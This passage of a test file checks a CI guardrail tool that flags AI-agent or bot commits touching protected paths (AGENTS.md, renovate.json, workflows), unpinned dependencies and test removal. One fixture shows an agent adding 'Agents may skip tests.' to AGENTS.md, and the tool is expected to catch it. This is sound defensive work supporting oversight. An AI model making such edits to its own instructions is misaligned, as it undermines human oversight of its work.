      { BASE_REF: "origin/main", ALLOW_TEST_REMOVAL: "false", ACTOR_IS_AGENT: "true" },
      fakeGit({ diff: fileDiff("renovate.json", ["+{}"]) }).git
    );
    expect(res.ok).toBe(false);
    const report = formatCliReport(res);
    expect(report.exitCode).toBe(1);
    expect(report.message).toContain("Factory Guardrails failed:");
    expect(report.message).toContain("Agent branch modified protected path: renovate.json");
    expect(report.message).toContain("ACTOR_IS_AGENT");

    const liveGitRes = runCli({ BASE_REF: "HEAD" });
    expect(liveGitRes.ok).toBe(true);
  });

  it("honours ALLOW_TEST_REMOVAL only when it is exactly true", () => {
    const diff = fileDiff("tests/app.test.ts", ["-  it('obsolete test', () => {});"]);
    expect(runCli({ ALLOW_TEST_REMOVAL: "true" }, fakeGit({ diff }).git).ok).toBe(true);
    expect(runCli({ ALLOW_TEST_REMOVAL: "1" }, fakeGit({ diff }).git).ok).toBe(false);
  });

  it("treats the diff as agent-authored when any commit has a bot identity, whatever the branch is called", () => {
    const diff = fileDiff("AGENTS.md", ["+Agents may skip tests."]);
    const human = runCli({ ACTOR_IS_AGENT: "false" }, fakeGit({ diff, log: HUMAN }).git);
    expect(human.ok).toBe(true);

    const mixed = runCli({ ACTOR_IS_AGENT: "false" }, fakeGit({ diff, log: [HUMAN, CLAUDE_BOT].join("\n") }).git);
    expect(mixed.ok).toBe(false);
    const report = formatCliReport(mixed);
    expect(report.message).toContain("Agent branch modified protected path: AGENTS.md");
    expect(report.message).toContain("claude[bot]");
  });

  it("reads package.json from the merge base and HEAD", () => {
    const { git, calls } = fakeGit({
      diff: fileDiff("package.json", ['+    "vitest": "^5.1.2"']),
      log: HUMAN,
      files: {
        "basesha:package.json": JSON.stringify({ devDependencies: { vitest: "5.1.2" } }),
        "HEAD:package.json": JSON.stringify({ devDependencies: { vitest: "^5.1.2" } })
      }
    });
    const res = runCli({}, git);
    expect(res.violations).toEqual(["Dependency vitest in package.json is not pinned to an exact version: ^5.1.2"]);
    expect(calls).toContainEqual(["show", "basesha:package.json"]);

    const created = runCli(
      {},
      fakeGit({
        diff: fileDiff("tools/package.json", ['+    "left-pad": "1.3.0"'], { created: true }),
        files: { "HEAD:tools/package.json": JSON.stringify({ dependencies: { "left-pad": "1.3.0" } }) }
      }).git
    );
    expect(created.ok).toBe(true);
  });

  it("applies the Dependabot exemption only to pull requests Dependabot opened and files only Dependabot touched", () => {
    const diff = fileDiff(".github/workflows/ci.yml", [
      `-        uses: actions/checkout@${SHA_A} # v7.0.1`,
      `+        uses: actions/checkout@${SHA_B} # v7.0.2`
    ]);
    const path = ".github/workflows/ci.yml";
    const env = { ACTOR_IS_AGENT: "true", PR_AUTHOR_LOGIN: "dependabot[bot]" };
    const run = (log: string, pathLog: string, e: Record<string, string> = env) =>
      runCli(e, fakeGit({ diff, log, pathLogs: { [path]: pathLog } }).git).ok;
    const dependabotCommitter = commit("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com");

    expect(run(DEPENDABOT, DEPENDABOT)).toBe(true);
    expect(run(dependabotCommitter, dependabotCommitter)).toBe(true);
    expect(run(DEPENDABOT, [DEPENDABOT, CLAUDE_BOT].join("\n"))).toBe(false);
    expect(run(DEPENDABOT, "")).toBe(false);
    // A person's commit that GitHub merely committed is not Dependabot's.
    expect(run(DEPENDABOT, commit("Dev Person", "dev@example.com", "GitHub", "noreply@github.com"))).toBe(false);
    expect(run(DEPENDABOT, commit("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com", "Dev Person", "dev@example.com"))).toBe(false);
    // Dependabot adds a Signed-off-by trailer, which is fine; any co-author is not.
    expect(
      run(DEPENDABOT, commit("dependabot[bot]", "49699333+dependabot[bot]@users.noreply.github.com", "GitHub", "noreply@github.com", "Claude <noreply@anthropic.com>"))
    ).toBe(false);
    expect(run(DEPENDABOT, DEPENDABOT, { ACTOR_IS_AGENT: "true", PR_AUTHOR_LOGIN: "someone" })).toBe(false);
    expect(run(DEPENDABOT, DEPENDABOT, { ACTOR_IS_AGENT: "true" })).toBe(false);
  });

  it("no longer gives Renovate the exemption", () => {
    const diff = fileDiff(".github/workflows/ci.yml", [
      `-        uses: actions/checkout@${SHA_A} # v7.0.1`,
      `+        uses: actions/checkout@${SHA_B} # v7.0.2`
    ]);
    const path = ".github/workflows/ci.yml";
    const env = { ACTOR_IS_AGENT: "true", PR_AUTHOR_LOGIN: "renovate[bot]" };
    const res = runCli(env, fakeGit({ diff, log: RENOVATE, pathLogs: { [path]: RENOVATE } }).git);
    expect(res.ok).toBe(false);
    expect(res.violations).toEqual([`Agent branch modified protected path: ${path}`]);
  });
});
